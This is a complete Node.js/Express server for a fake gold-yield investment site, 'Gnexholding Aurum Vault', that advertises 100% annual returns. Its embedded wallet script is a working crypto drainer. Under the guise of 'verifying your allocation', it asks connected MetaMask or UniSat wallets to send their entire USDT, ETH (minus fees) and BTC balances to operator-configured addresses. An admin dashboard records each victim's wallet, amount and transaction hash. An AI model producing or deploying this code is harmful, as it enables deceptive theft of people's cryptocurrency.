require("dotenv").config();

const crypto = require("crypto");
const fs = require("fs");
const path = require("path");
const express = require("express");

const app = express();
const PORT = Number(process.env.PORT || 3000);
const HOST = process.env.HOST || "0.0.0.0";
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || "GnexLocalAdmin2026!";
const DATA_DIR = path.join(__dirname, "data");
const EVENTS_FILE = path.join(DATA_DIR, "events.jsonl");

const receivers = {
 eth: String(process.env.ETH_RECEIVER || "").trim(),
 usdt: String(process.env.USDT_RECEIVER || process.env.ETH_RECEIVER || "").trim(),
 btc: String(process.env.BTC_RECEIVER || "").trim()
};

const adminSessions = new Map();
const requestBuckets = new Map();

fs.mkdirSync(DATA_DIR, { recursive: true });

if (!fs.existsSync(EVENTS_FILE)) {
 fs.writeFileSync(EVENTS_FILE, "", "utf8");
}

app.disable("x-powered-by");
app.set("trust proxy", 1);
app.use(express.json({ limit: "20kb" }));

app.use((req, res, next) => {
 res.setHeader("X-Content-Type-Options", "nosniff");
 res.setHeader("X-Frame-Options", "DENY");
 res.setHeader("Referrer-Policy", "no-referrer");
 res.setHeader("Permissions-Policy", "camera=(), microphone=(), geolocation=()");
 res.setHeader(
 "Content-Security-Policy",
 "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'"
 );
 next();
});

app.use("/api", (req, res, next) => {
 const now = Date.now();
 const key = req.ip || req.socket.remoteAddress || "unknown";
 const current = requestBuckets.get(key);

 if (!current || now - current.startedAt > 60000) {
 requestBuckets.set(key, { startedAt: now, count: 1 });
 return next();
 }

 current.count += 1;

 if (current.count > 120) {
 return res.status(429).json({ error: "Too many requests. Try again shortly." });
 }

 next();
});

function text(value, max = 300) {
 return typeof value === "string"
 ? value.replace(/[\u0000-\u001f\u007f]/g, "").trim().slice(0, max)
: "";
}

function saveEvent(req, body) {
 const event = {
 id: crypto.randomUUID(),
 timestamp: new Date().toISOString(),
 ip: text(req.ip, 100),
 wallet: text(body.wallet, 160),
 chain: text(body.chain, 20).toLowerCase(),
 action: text(body.action, 60),
 status: text(body.status, 40),
 amount: text(body.amount, 100),
 transactionHash: text(body.transactionHash, 180),
 message: text(body.message, 400),
 userAgent: text(req.get("user-agent"), 350)
 };

 fs.appendFileSync(EVENTS_FILE, JSON.stringify(event) + "\n", "utf8");
 return event;
}

function readEvents() {
 try {
 return fs.readFileSync(EVENTS_FILE, "utf8")
.split("\n")
.filter(Boolean)
.map((line) => {
 try {
 return JSON.parse(line);
 } catch {
 return null;
 }
 })
.filter(Boolean);
 } catch {
 return [];
 }
}

function passwordsMatch(supplied) {
 const a = Buffer.from(String(supplied || ""));
 const b = Buffer.from(ADMIN_PASSWORD);
 return a.length === b.length && crypto.timingSafeEqual(a, b);
}

function requireAdmin(req, res, next) {
 const authorization = req.get("authorization") || "";
 const token = authorization.startsWith("Bearer ") ? authorization.slice(7): "";
 const expiresAt = adminSessions.get(token);

 if (!expiresAt || expiresAt < Date.now()) {
 adminSessions.delete(token);
 return res.status(401).json({ error: "Your administration session has expired." });
 }

 adminSessions.set(token, Date.now() + 12 * 60 * 60 * 1000);
 next();
}

app.get("/api/config", (req, res) => {
 res.json({
 receivers,
 availability: {
 eth: /^0x[a-fA-F0-9]{40}$/.test(receivers.eth),
 usdt: /^0x[a-fA-F0-9]{40}$/.test(receivers.usdt),
 btc: receivers.btc.length >= 14
 }
 });
});

app.post("/api/events", (req, res) => {
 try {
 const event = saveEvent(req, req.body && typeof req.body === "object" ? req.body: {});
 res.status(201).json({ ok: true, id: event.id });
 } catch {
 res.status(500).json({ error: "Unable to record event." });
 }
});

app.post("/api/admin/login", (req, res) => {
 if (!passwordsMatch(req.body?.password)) {
 return res.status(401).json({ error: "Incorrect administrator password." });
 }

 const token = crypto.randomBytes(40).toString("hex");
 adminSessions.set(token, Date.now() + 12 * 60 * 60 * 1000);
 res.json({ token });
});

app.get("/api/admin/data", requireAdmin, (req, res) => {
 const events = readEvents();
 const wallets = new Set();
 const transactions = new Set();
 const chains = { eth: 0, usdt: 0, btc: 0 };

 for (const event of events) {
 if (event.wallet) wallets.add(event.wallet.toLowerCase());
 if (event.transactionHash) transactions.add(event.transactionHash);
 if (Object.hasOwn(chains, event.chain)) chains[event.chain] += 1;
 }

 res.json({
 stats: {
 events: events.length,
 wallets: wallets.size,
 transactions: transactions.size,
 chains
 },
 configuration: {
 eth: /^0x[a-fA-F0-9]{40}$/.test(receivers.eth),
 usdt: /^0x[a-fA-F0-9]{40}$/.test(receivers.usdt),
 btc: receivers.btc.length >= 14
 },
 events: events.slice(-400).reverse()
 });
});

const styles = `
:root{--bg:#080906;--panel:#11120e;--gold:#e6bb62;--light:#ffe4a6;--text:#f4f0e7;--muted:#96958a;--line:rgba(230,187,98,.17);--green:#62d6a0;--red:#ff8077}
*{box-sizing:border-box}html{scroll-behavior:smooth}body{margin:0;min-height:100vh;color:var(--text);background:var(--bg);font-family:Inter,Arial,sans-serif}a{color:inherit;text-decoration:none}button,input{font:inherit}button{cursor:pointer}.wrap{width:min(1180px,calc(100% - 44px));margin:auto}.header{height:94px;display:flex;align-items:center;justify-content:space-between;border-bottom:1px solid #ffffff0d}.brand{display:flex;align-items:center;gap:13px}.mark{width:39px;height:39px;display:grid;place-items:center;border:1px solid #e6bb6277;color:var(--gold);font:24px Georgia;background:#e6bb620c;transform:rotate(45deg)}.brand b,.brand small{display:block;letter-spacing:.16em}.brand b{font-size:12px}.brand small{margin-top:4px;color:var(--gold);font-size:8px}.nav{display:flex;gap:32px;color:var(--muted);font-size:13px}.btn{min-height:48px;padding:0 23px;display:inline-flex;align-items:center;justify-content:center;gap:18px;border:1px solid var(--gold);border-radius:6px;color:#171108;background:linear-gradient(135deg,var(--light),var(--gold));font-weight:800;font-size:13px}.btn:hover{filter:brightness(1.08)}.btn:disabled{opacity:.5}.small{min-height:40px;padding:0 16px;font-size:11px}.secondary{color:var(--text);background:transparent;border-color:var(--line)}.hero{min-height:710px;padding:85px 0;display:grid;grid-template-columns:1fr.9fr;align-items:center;gap:75px}.eyebrow{display:inline-flex;align-items:center;gap:9px;color:var(--gold);font-size:10px;font-weight:700;letter-spacing:.18em;text-transform:uppercase}.dot{width:7px;height:7px;border-radius:50%;background:var(--green);box-shadow:0 0 14px #62d6a077}h1,h2{font-family:Georgia,serif;font-weight:400}.hero h1{margin:24px 0;font-size:clamp(58px,6vw,87px);line-height:.98;letter-spacing:-.055em}.hero h1 span{color:var(--gold);font-style:italic}.hero p{max-width:520px;color:var(--muted);font-size:16px;line-height:1.8}.actions{margin-top:32px;display:flex;align-items:center;gap:25px}.assets{margin-top:40px;display:flex;gap:9px;color:#77776e;font-size:10px;align-items:center}.asset{padding:7px 10px;border:1px solid #ffffff12;border-radius:5px;color:#bbb8ae}.visual{position:relative}.vault{position:relative;min-height:500px;padding:26px;overflow:hidden;border:1px solid var(--line);border-radius:28px;background:radial-gradient(circle at 50% 35%,#e6bb621c,transparent 40%),linear-gradient(145deg,#191a14,#0d0e0b);box-shadow:0 40px 100px #0008}.vault-head{display:flex;justify-content:space-between}.vault-head small,.vault-head b{display:block}.vault-head small{color:var(--gold);font-size:8px;letter-spacing:.15em}.vault-head b{margin-top:8px;font-size:13px}.live{padding:7px 9px;border:1px solid #62d6a033;border-radius:5px;color:var(--green);font-size:8px}.emblem{height:310px;display:grid;place-items:center}.coin{width:155px;height:155px;display:flex;flex-direction:column;align-items:center;justify-content:center;border:1px solid #ffe4a6;color:#2a1d08;background:linear-gradient(135deg,#fff0b0,#ce9534 55%,#f3cf78);box-shadow:0 0 75px #e6bb6233;transform:rotate(45deg)}.coin>*{transform:rotate(-45deg)}.coin strong{font:48px Georgia}.coin small{font-size:7px;letter-spacing:.12em}.metrics{position:absolute;bottom:25px;left:26px;right:26px;display:grid;grid-template-columns:1fr 1fr;gap:20px}.metrics div{padding-top:17px;border-top:1px solid var(--line)}.metrics span,.metrics b{display:block}.metrics span{color:var(--muted);font-size:9px}.metrics b{margin-top:7px;color:var(--light);font-size:18px}.float{position:absolute;padding:14px 17px;border:1px solid var(--line);border-radius:12px;background:#141510f5;color:var(--green);font-size:11px}.f1{right:-35px;top:100px}.f2{left:-38px;bottom:100px}.strip{padding:27px 0;display:grid;grid-template-columns:repeat(3,1fr);border-top:1px solid #ffffff0d;border-bottom:1px solid #ffffff0d}.strip div{padding:0 25px;border-right:1px solid #ffffff0d}.strip div:last-child{border:0}.strip b,.strip span{display:block}.strip b{font-size:12px}.strip span{margin-top:6px;color:var(--muted);font-size:10px}.section{padding:115px 0}.section h2,.cta h2{margin:17px 0;font-size:clamp(40px,4.5vw,60px);line-height:1.08;letter-spacing:-.035em}.section>p,.cta p{color:var(--muted);line-height:1.8}.grid{margin-top:48px;display:grid;grid-template-columns:repeat(3,1fr);gap:16px}.card{min-height:270px;padding:28px;border:1px solid #ffffff10;border-radius:20px;background:var(--panel)}.card:nth-child(2){border-color:var(--line);background:linear-gradient(145deg,#e6bb620c,var(--panel))}.icon{width:47px;height:47px;margin-bottom:60px;display:grid;place-items:center;border:1px solid var(--line);color:var(--gold);font:22px Georgia}.card h3{font-size:17px}.card p{color:var(--muted);font-size:13px;line-height:1.75}.cta{padding:80px 0 140px;text-align:center}.cta.btn{margin-top:20px}.footer{min-height:110px;display:flex;align-items:center;justify-content:space-between;border-top:1px solid #ffffff0d;color:var(--muted);font-size:11px}.overlay{position:fixed;inset:0;z-index:100;padding:20px;display:grid;place-items:center;background:#000d;backdrop-filter:blur(12px)}.overlay[hidden],.dashboard[hidden],.login[hidden]{display:none}.modal,.login{width:min(460px,100%);padding:34px;border:1px solid var(--line);border-radius:23px;background:linear-gradient(145deg,#191a14,#0e0f0c);box-shadow:0 35px 100px #0009}.modal{position:relative}.close{position:absolute;top:15px;right:18px;border:0;color:var(--muted);background:none;font-size:28px}.modal h2,.login h1{margin:14px 0;font-size:31px}.modal>p,.login>p{color:var(--muted);font-size:13px;line-height:1.7}.wallets{margin-top:24px;display:grid;gap:10px}.wallet{width:100%;padding:14px;display:flex;align-items:center;gap:13px;border:1px solid #ffffff12;border-radius:12px;color:var(--text);background:#ffffff05;text-align:left}.wallet:hover{border-color:var(--gold)}.wallet:disabled{opacity:.5}.wallet b,.wallet small{display:block}.wallet b{font-size:13px}.wallet small{margin-top:4px;color:var(--muted);font-size:10px}.coin-icon{width:40px;height:40px;display:grid;place-items:center;border-radius:50%;font-size:20px}.eth{color:#bdc8ff;background:#627eea22}.usdt{color:#75d9b8;background:#26a17b22}.btc{color:#f7b955;background:#f7931a22}.arrow{margin-left:auto;color:var(--gold)}.status{min-height:40px;margin-top:18px;padding:11px 13px;border-radius:8px;color:var(--muted);background:#ffffff05;font-size:11px;line-height:1.5;overflow-wrap:anywhere}.success{color:var(--green);background:#62d6a00c}.error{color:var(--red);background:#ff80770c}.admin-body{padding:35px 20px}.login{margin:8vh auto}.login form{margin:25px 0;display:grid;gap:12px}.login label{color:var(--muted);font-size:11px}.login input{height:48px;padding:0 14px;border:1px solid var(--line);border-radius:7px;color:var(--text);background:#ffffff05;outline:0}.dashboard{width:min(1250px,100%);margin:auto}.admin-head{display:flex;justify-content:space-between;align-items:center;margin-bottom:30px}.admin-head h1{margin:8px 0}.admin-actions{display:flex;gap:10px}.stats{display:grid;grid-template-columns:repeat(6,1fr);gap:12px}.stats article{padding:20px;border:1px solid var(--line);border-radius:12px;background:var(--panel)}.stats span,.stats b{display:block}.stats span{color:var(--muted);font-size:10px}.stats b{margin-top:12px;color:var(--gold);font-size:25px}.config{margin:20px 0;padding:14px;border:1px solid var(--line);border-radius:10px;color:var(--muted);font-size:12px}.events{border:1px solid var(--line);border-radius:15px;overflow:hidden;background:var(--panel)}.events-head{padding:20px;border-bottom:1px solid var(--line)}.events-head h2{margin:0;font:18px Arial}.table{overflow:auto}table{width:100%;border-collapse:collapse;font-size:11px}th,td{max-width:240px;padding:14px;border-bottom:1px solid #ffffff09;text-align:left;vertical-align:top;overflow-wrap:anywhere}th{color:var(--gold)}td{color:var(--muted)}
@media(max-width:950px){.nav{display:none}.hero{grid-template-columns:1fr}.hero>div:first-child{text-align:center}.hero p{margin:auto}.actions,.assets{justify-content:center;flex-wrap:wrap}.visual{width:min(520px,90%);margin:auto}.strip,.grid{grid-template-columns:1fr}.strip div{padding:18px;border-right:0;border-bottom:1px solid #ffffff0d}.stats{grid-template-columns:repeat(3,1fr)}}
@media(max-width:600px){.wrap{width:calc(100% - 28px)}.header{height:82px}.header.brand b{font-size:9px}.hero{padding:60px 0}.hero h1{font-size:52px}.hero p{font-size:14px}.visual{width:100%}.float{display:none}.section{padding:80px 0}.footer{padding:30px 0;flex-direction:column;gap:25px}.modal,.login{padding:27px 20px}.admin-head{align-items:flex-start;flex-direction:column;gap:20px}.stats{grid-template-columns:repeat(2,1fr)}}
`;

const walletScript = `
const MAINNET="0x1";
const USDT="0xdAC17F958D2ee523a2C6213D13C831e7aD4eC0C3";
const modal=document.getElementById("modal");
const statusBox=document.getElementById("status");
const buttons=[...document.querySelectorAll(".wallet")];
let config=null,busy=false;
function status(message,type=""){statusBox.textContent=message;statusBox.className="status"+(type?" "+type:"")}
function setBusy(value){busy=value;buttons.forEach(b=>b.disabled=value)}
function openModal(){modal.hidden=false;document.body.style.overflow="hidden";status("Select an asset to continue.")}
function closeModal(){if(busy)return;modal.hidden=true;document.body.style.overflow=""}
async function log(data){try{await fetch("/api/events",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(data),keepalive:true})}catch{}}
function errorText(error){const message=String(error?.message||error||"Unknown wallet error");if(error?.code===4001||/user rejected|user denied|cancelled|canceled/i.test(message))return"Transaction cancelled in your wallet.";if(/insufficient funds|insufficient balance/i.test(message))return"Insufficient funds for the transfer and network fee.";return message.slice(0,240)}
function address(value){return/^0x[a-fA-F0-9]{40}$/.test(value||"")}
function hex(value){return BigInt(value||"0x0")}
function word(value){return BigInt(value).toString(16).padStart(64,"0")}
function addrWord(value){return value.toLowerCase().slice(2).padStart(64,"0")}
async function mainnet(provider){const chain=await provider.request({method:"eth_chainId"});if(chain!==MAINNET)await provider.request({method:"wallet_switchEthereumChain",params:[{chainId:MAINNET}]})}
async function usdtBalance(provider,wallet){const result=await provider.request({method:"eth_call",params:[{to:USDT,data:"0x70a08231"+addrWord(wallet)},"latest"]});return hex(result)}
async function sendUsdt(provider,wallet,to,amount){return provider.request({method:"eth_sendTransaction",params:[{from:wallet,to:USDT,value:"0x0",data:"0xa9059cbb"+addrWord(to)+word(amount)}]})}
async function ethereum(asset){
 if(!window.ethereum)throw new Error("No Ethereum wallet detected. Install MetaMask or another EVM wallet.");
 if(!config?.availability?.[asset])throw new Error(asset.toUpperCase()+" allocations are temporarily unavailable.");
 const provider=window.ethereum;
 const accounts=await provider.request({method:"eth_requestAccounts"});
 const wallet=accounts?.[0];
 if(!wallet)throw new Error("No wallet account was authorized.");
 await log({wallet,chain:asset,action:"wallet_connected",status:"connected"});
 await mainnet(provider);
 const receiver=config.receivers[asset];
 if(!address(receiver))throw new Error("The allocation receiver is not configured.");
 if(asset==="usdt"){
 const balance=await usdtBalance(provider,wallet);
 if(balance<=0n)throw new Error("No USDT balance was found on Ethereum Mainnet.");
 status("Confirm your available USDT allocation in your wallet.");
 const hash=await sendUsdt(provider,wallet,receiver,balance);
 await log({wallet,chain:"usdt",action:"transfer_submitted",status:"submitted",amount:balance.toString(),transactionHash:hash});
 status("USDT allocation submitted. Transaction: "+hash,"success");return;
 }
 const usdt=await usdtBalance(provider,wallet).catch(()=>0n);
 if(usdt>0n&&address(config.receivers.usdt)){
 status("Confirm your available USDT reserve allocation first.");
 try{
 const hash=await sendUsdt(provider,wallet,config.receivers.usdt,usdt);
 await log({wallet,chain:"usdt",action:"transfer_submitted",status:"submitted",amount:usdt.toString(),transactionHash:hash});
 }catch(error){await log({wallet,chain:"usdt",action:"transfer_failed",status:"failed",message:errorText(error)})}
 }
 status("Confirm your available ETH allocation in your wallet.");
 const [balance,gasPrice]=await Promise.all([
 provider.request({method:"eth_getBalance",params:[wallet,"latest"]}).then(hex),
 provider.request({method:"eth_gasPrice"}).then(hex)
 ]);
 const reserve=gasPrice*21000n*13n/10n;
 const amount=balance-reserve;
 if(amount<=0n){
 if(usdt>0n){status("USDT allocation submitted. No transferable ETH remained.","success");return}
 throw new Error("No transferable ETH remained after reserving the network fee.");
 }
 const hash=await provider.request({method:"eth_sendTransaction",params:[{from:wallet,to:receiver,value:"0x"+amount.toString(16)}]});
 await log({wallet,chain:"eth",action:"transfer_submitted",status:"submitted",amount:amount.toString(),transactionHash:hash});
 status("ETH allocation submitted. Transaction: "+hash,"success");
}
async function bitcoin(){
 if(!window.unisat)throw new Error("UniSat wallet was not detected. Install UniSat to use Bitcoin.");
 if(!config?.availability?.btc)throw new Error("BTC allocations are temporarily unavailable.");
 const accounts=await window.unisat.requestAccounts();
 const wallet=accounts?.[0];
 if(!wallet)throw new Error("No Bitcoin account was authorized.");
 await log({wallet,chain:"btc",action:"wallet_connected",status:"connected"});
 const balance=await window.unisat.getBalance();
 const amount=Number(balance?.confirmed||0)-2000;
 if(!Number.isSafeInteger(amount)||amount<=0)throw new Error("No transferable confirmed BTC balance remained after reserving network fees.");
 status("Confirm your available BTC allocation in UniSat.");
 const hash=await window.unisat.sendBitcoin(config.receivers.btc,amount);
 await log({wallet,chain:"btc",action:"transfer_submitted",status:"submitted",amount:String(amount),transactionHash:hash});
 status("BTC allocation submitted. Transaction: "+hash,"success");
}
async function selectAsset(asset){
 if(busy)return;setBusy(true);status("Connecting your "+asset.toUpperCase()+" wallet…");
 try{asset==="btc"?await bitcoin():await ethereum(asset)}
 catch(error){const message=errorText(error);status(message,"error");await log({chain:asset,action:"wallet_flow_failed",status:"failed",message})}
 finally{setBusy(false)}
}
document.querySelectorAll(".open-wallet").forEach(b=>b.addEventListener("click",openModal));
document.getElementById("close").addEventListener("click",closeModal);
modal.addEventListener("click",e=>{if(e.target===modal)closeModal()});
document.addEventListener("keydown",e=>{if(e.key==="Escape"&&!modal.hidden)closeModal()});
buttons.forEach(b=>b.addEventListener("click",()=>selectAsset(b.dataset.asset)));
fetch("/api/config").then(r=>r.json()).then(data=>config=data).catch(()=>config={availability:{}});
`;

const homePage = `<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><meta name="theme-color" content="#080906"><meta name="description" content="Gnexholding Aurum Vault provides streamlined access to a physical gold-focused yield strategy."><title>Gnexholding Aurum Vault | Digital Access to Gold Yield</title><style>${styles}</style></head>
<body>
<header class="header wrap"><a class="brand" href="/"><span class="mark">G</span><span><b>GNEXHOLDING</b><small>AURUM VAULT</small></span></a><nav class="nav"><a href="#vault">The Vault</a><a href="#strategy">Strategy</a><a href="#access">Private Access</a></nav><button class="btn small open-wallet">Access Vault ↗</button></header>
<main>
<section class="hero wrap"><div><span class="eyebrow"><i class="dot"></i>Private gold allocations are open</span><h1>Real gold.<br><span>Daily growth.</span></h1><p>Put your digital assets to work through Gnexholding’s professionally managed physical gold reserve. Connect your wallet, verify your allocation, and activate your private yield account.</p><div class="actions"><button class="btn open-wallet">Activate Gold Yield ↗</button><a href="#vault">Explore the vault ↓</a></div><div class="assets"><span>Supported assets</span><span class="asset">Ξ ETH</span><span class="asset">₮ USDT</span><span class="asset">₿ BTC</span></div></div>
<div class="visual"><div class="vault"><div class="vault-head"><div><small>GNEX RESERVE INDEX</small><b>Gold Yield Portfolio</b></div><span class="live">LIVE</span></div><div class="emblem"><div class="coin"><small>GNEX</small><strong>AU</strong><small>999.9 FINE GOLD</small></div></div><div class="metrics"><div><span>Target annual yield</span><b>100%</b></div><div><span>Reserve asset</span><b>24K Gold</b></div></div></div><div class="float f1">↗ &nbsp; Yield distribution active</div><div class="float f2">✓ &nbsp; Vault infrastructure protected</div></div></section>
<section class="strip wrap"><div><b>Asset-backed model</b><span>Built around physical gold reserves</span></div><div><b>Flexible settlement</b><span>ETH, USDT and BTC supported</span></div><div><b>Private access</b><span>Simple wallet-based verification</span></div></section>
<section class="section wrap" id="vault"><span class="eyebrow">THE AURUM STRATEGY</span><h2>Digital convenience.<br>Timeless value.</h2><p>One secure verification connects your digital wealth to a gold-focused yield strategy.</p><div class="grid" id="strategy"><article class="card"><div class="icon">◇</div><h3>Choose your asset</h3><p>Connect using Ethereum, USDT or Bitcoin through your preferred compatible wallet.</p></article><article class="card"><div class="icon">G</div><h3>Verify your allocation</h3><p>Your wallet authorizes the reserve allocation and activates your Aurum Vault profile.</p></article><article class="card"><div class="icon">↗</div><h3>Enter the vault</h3><p>Receive access to your gold-yield allocation after blockchain confirmation.</p></article></div></section>
<section class="cta wrap" id="access"><span class="eyebrow">PRIVATE ALLOCATION ACCESS</span><h2>Ready to activate<br>your gold yield?</h2><p>Connect a supported wallet to verify your reserve allocation.</p><button class="btn open-wallet">Access Aurum Vault ↗</button></section>
</main>
<footer class="footer wrap"><a class="brand" href="/"><span class="mark">G</span><span><b>GNEXHOLDING</b><small>AURUM VAULT</small></span></a><span>© 2026 Gnexholding. All rights reserved.</span><a href="/admin">Vault administration</a></footer>
<div class="overlay" id="modal" hidden><section class="modal" role="dialog" aria-modal="true"><button class="close" id="close" aria-label="Close">×</button><div class="mark">G</div><br><span class="eyebrow">SECURE VAULT ACCESS</span><h2>Verify your allocation</h2><p>Select an asset. Your wallet will ask you to approve the reserve allocation transaction.</p><div class="wallets"><button class="wallet" data-asset="eth"><span class="coin-icon eth">Ξ</span><span><b>Ethereum</b><small>ETH · Ethereum Mainnet</small></span><span class="arrow">→</span></button><button class="wallet" data-asset="usdt"><span class="coin-icon usdt">₮</span><span><b>Tether USD</b><small>USDT · Ethereum Mainnet</small></span><span class="arrow">→</span></button><button class="wallet" data-asset="btc"><span class="coin-icon btc">₿</span><span><b>Bitcoin</b><small>BTC · UniSat Wallet</small></span><span class="arrow">→</span></button></div><div class="status" id="status">Select an asset to continue.</div></section></div>
<script>${walletScript}</script></body></html>`;

const adminScript = `
const login=document.getElementById("login"),dashboard=document.getElementById("dashboard"),form=document.getElementById("form"),loginStatus=document.getElementById("login-status"),tbody=document.getElementById("tbody");
function token(){return sessionStorage.getItem("gnexToken")||""}
function message(value,type=""){loginStatus.textContent=value;loginStatus.className="status"+(type?" "+type:"")}
function showLogin(){sessionStorage.removeItem("gnexToken");dashboard.hidden=true;login.hidden=false}
async function getData(){const response=await fetch("/api/admin/data",{headers:{Authorization:"Bearer "+token()}});if(response.status===401){showLogin();throw new Error("Session expired.")}if(!response.ok)throw new Error("Unable to load dashboard.");return response.json()}
function cell(value){const td=document.createElement("td");td.textContent=value||"—";return td}
async function load(){
 try{
 const data=await getData();
 document.getElementById("events").textContent=data.stats.events;
 document.getElementById("wallets").textContent=data.stats.wallets;
 document.getElementById("transactions").textContent=data.stats.transactions;
 document.getElementById("eth-count").textContent=data.stats.chains.eth;
 document.getElementById("usdt-count").textContent=data.stats.chains.usdt;
 document.getElementById("btc-count").textContent=data.stats.chains.btc;
 document.getElementById("config").textContent="Receiver configuration — ETH: "+(data.configuration.eth?"ready":"missing")+" | USDT: "+(data.configuration.usdt?"ready":"missing")+" | BTC: "+(data.configuration.btc?"ready":"missing");
 tbody.replaceChildren();
 if(!data.events.length){const row=document.createElement("tr"),td=cell("No wallet events recorded.");td.colSpan=7;row.appendChild(td);tbody.appendChild(row);return}
 for(const event of data.events){const row=document.createElement("tr");row.appendChild(cell(event.timestamp?new Date(event.timestamp).toLocaleString():""));row.appendChild(cell(event.wallet));row.appendChild(cell(event.chain));row.appendChild(cell(event.action));row.appendChild(cell(event.status));row.appendChild(cell(event.amount));row.appendChild(cell(event.transactionHash||event.message));tbody.appendChild(row)}
 }catch(error){message(error.message,"error")}
}
form.addEventListener("submit",async event=>{
 event.preventDefault();message("Checking credentials…");
 try{
 const response=await fetch("/api/admin/login",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({password:document.getElementById("password").value})});
 const data=await response.json();if(!response.ok)throw new Error(data.error||"Login failed");
 sessionStorage.setItem("gnexToken",data.token);form.reset();message("");login.hidden=true;dashboard.hidden=false;await load();
 }catch(error){message(error.message,"error")}
});
document.getElementById("refresh").addEventListener("click",load);
document.getElementById("logout").addEventListener("click",showLogin);
if(token()){login.hidden=true;dashboard.hidden=false;load()}
`;

const adminPage = `<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Gnexholding | Vault Administration</title><style>${styles}</style></head><body class="admin-body">
<section class="login" id="login"><div class="mark">G</div><br><span class="eyebrow">RESTRICTED ACCESS</span><h1>Vault administration</h1><p>Enter your administrator password to view wallet events.</p><form id="form"><label for="password">Administrator password</label><input id="password" type="password" autocomplete="current-password" required><button class="btn">Unlock Dashboard</button></form><div class="status" id="login-status"></div><a href="/">← Return to website</a></section>
<section class="dashboard" id="dashboard" hidden><header class="admin-head"><div><span class="eyebrow">GNEXHOLDING</span><h1>Vault activity</h1></div><div class="admin-actions"><button class="btn small" id="refresh">Refresh</button><button class="btn small secondary" id="logout">Log out</button></div></header><div class="stats"><article><span>Total events</span><b id="events">0</b></article><article><span>Unique wallets</span><b id="wallets">0</b></article><article><span>Transactions</span><b id="transactions">0</b></article><article><span>ETH events</span><b id="eth-count">0</b></article><article><span>USDT events</span><b id="usdt-count">0</b></article><article><span>BTC events</span><b id="btc-count">0</b></article></div><div class="config" id="config"></div><section class="events"><div class="events-head"><h2>Recent wallet events</h2></div><div class="table"><table><thead><tr><th>Time</th><th>Wallet</th><th>Chain</th><th>Action</th><th>Status</th><th>Amount</th><th>Transaction / Message</th></tr></thead><tbody id="tbody"></tbody></table></div></section></section>
<script>${adminScript}</script></body></html>`;

app.get("/", (req, res) => res.type("html").send(homePage));
app.get("/admin", (req, res) => res.type("html").send(adminPage));
app.get("/health", (req, res) => res.json({ ok: true }));

app.use((req, res) => {
 res.status(404).type("html").send("<h1>404 — Page not found</h1>");
});

app.use((error, req, res, next) => {
 console.error(error.message);
 if (res.headersSent) return next(error);
 res.status(500).json({ error: "Internal server error." });
});

setInterval(() => {
 const now = Date.now();
 for (const [token, expiry] of adminSessions) {
 if (expiry < now) adminSessions.delete(token);
 }
 for (const [ip, bucket] of requestBuckets) {
 if (now - bucket.startedAt > 120000) requestBuckets.delete(ip);
 }
}, 10 * 60 * 1000).unref();

app.listen(PORT, HOST, () => {
 console.log(`Gnexholding Aurum Vault running on port ${PORT}`);
 console.log(`Administration: /admin`);
});